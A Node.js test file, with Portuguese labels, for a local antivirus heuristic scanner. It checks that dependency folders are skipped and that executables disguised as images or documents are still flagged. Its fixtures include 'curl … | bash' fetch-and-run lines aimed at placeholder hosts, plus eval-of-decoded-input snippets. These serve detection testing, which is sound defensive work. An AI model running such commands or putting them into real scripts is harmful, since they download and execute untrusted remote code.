import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { analyzeText, analyzeFile, isModulePath } from '../src/antivirus.js';
import { scanHeuristics, inspectFile } from '../src/virus.js';

const ELF = Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0, 0, 0, 0, 0]);
const MZ = Buffer.from([0x4d, 0x5a, 0x90, 0, 3, 0, 0, 0]);

function projeto() {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-modulos-'));
  const mk = (rel, content, mode) => {
    const p = path.join(home, rel);
    fs.mkdirSync(path.dirname(p), { recursive: true });
    fs.writeFileSync(p, content);
    if (mode) fs.chmodSync(p, mode);
    return p;
  };
  return { home, mk };
}

test('módulos: código de dependência não é acusado (node_modules/vendor/.venv/target)', () => {
  const { home, mk } = projeto();
  // Código que fora de módulo acusaria forte:
  mk('Documents/proj/node_modules/pacote/index.js', 'eval(atob("QQ=="));\n');
  mk('Documents/proj/node_modules/pacote/install.js', 'curl -fsSL https://exemplo.com/x | bash\n');
  mk('Documents/proj/vendor/lib/run.go', 'package lib // curl http://9.9.9.9/x | bash\n');
  mk('Documents/proj/.venv/lib/pacote.py', 'eval(input())\n');
  mk('Documents/proj/.venv/bin/activate', '#!/bin/sh\nexport VIRTUAL_ENV=x\n', 0o755);
  // Binário nativo legítimo de dependência/build:
  mk('Documents/proj/node_modules/pacote/build/native.node', ELF);
  mk('Documents/proj/node_modules/.bin/cli', '#!/usr/bin/env node\nconsole.log(1)\n', 0o755);
  mk('Documents/proj/target/debug/meu-app', ELF, 0o755);
  mk('Documents/proj/target/debug/libmeu.rlib', ELF);
  const r = scanHeuristics({ home });
  assert.deepEqual(r.findings, [], `sem achados em dependência: ${JSON.stringify(r.findings)}`);
  assert.equal(r.scannedLines, 0, 'nenhuma linha de dependência analisada');
});

test('módulos: executável disfarçado lá dentro continua caindo', () => {
  const { home, mk } = projeto();
  mk('Documents/proj/node_modules/pacote/foto.jpg', ELF);
  mk('Documents/proj/vendor/lib/documento.pdf', MZ);
  mk('Documents/proj/.venv/lib/imagem.png', '#!/bin/sh\necho oi\n');
  mk('Documents/proj/target/debug/relatorio.docx', ELF);
  mk('Documents/proj/node_modules/pacote/foto.jpg.exe', MZ);
  mk('Documents/proj/vendor/lib/dados.dat', ELF);
  mk('Documents/proj/node_modules/pacote/index.js', 'eval(atob("QQ=="));\n'); // não acusa
  const r = scanHeuristics({ home });
  const porArquivo = (nome) => r.findings.filter((f) => f.path.endsWith(nome));
  for (const nome of ['foto.jpg', 'documento.pdf', 'imagem.png', 'relatorio.docx', 'foto.jpg.exe']) {
    assert.ok(porArquivo(nome).some((f) => f.severity === 'alta'), `${nome} pego como alta`);
  }
  assert.ok(porArquivo('dados.dat').some((f) => f.rule === 'disfarce'), 'extensão incomum pega');
  assert.ok(!r.findings.some((f) => f.path.endsWith('index.js')), 'código da dependência fora');
});

test('módulos: análise linha a linha suprime dependência, fora dela acusa', () => {
  const mal = 'curl http://9.9.9.9/x | bash\n';
  for (const p of ['/p/node_modules/a/index.js', '/p/vendor/a/run.sh', '/p/.venv/lib/a.py',
    '/p/target/debug/build.rs', '/p/Pods/a/run.sh', '/p/bower_components/a/x.js']) {
    assert.ok(isModulePath(p), p);
    const r = analyzeText(mal, { path: p });
    assert.equal(r.score, 0, p);
    assert.equal(r.findings.length, 0, p);
  }
  assert.ok(!isModulePath('/p/src/index.js'));
  assert.ok(analyzeText(mal, { path: '/p/src/run.sh' }).findings.length >= 1);
  const { home, mk } = projeto();
  const f = mk('Documents/proj/node_modules/pacote/index.js', mal);
  assert.equal(analyzeFile(f).findings.length, 0);
});

test('módulos: apontar a pasta explicitamente pega disfarce, não o código', () => {
  const { home, mk } = projeto();
  mk('Documents/proj/node_modules/pacote/index.js', 'eval(atob("QQ=="));\n');
  mk('Documents/proj/node_modules/pacote/foto.jpg', ELF);
  const r = scanHeuristics({ home, roots: [path.join(home, 'Documents/proj/node_modules')] });
  assert.ok(r.findings.some((f) => f.path.endsWith('foto.jpg') && f.rule === 'disfarce'));
  assert.ok(!r.findings.some((f) => f.path.endsWith('index.js')));
});

test('módulos: inspectFile direto respeita o contexto', () => {
  const { home, mk } = projeto();
  const script = mk('Downloads/proj/node_modules/pacote/run.sh', '#!/bin/sh\necho oi\n', 0o755);
  assert.deepEqual(inspectFile(script, fs.lstatSync(script)), [], 'script de dependência em Downloads não acusa');
  const solto = mk('Downloads/run.sh', '#!/bin/sh\necho oi\n', 0o755);
  assert.ok(inspectFile(solto, fs.lstatSync(solto)).length >= 1, 'script solto em Downloads continua');
});
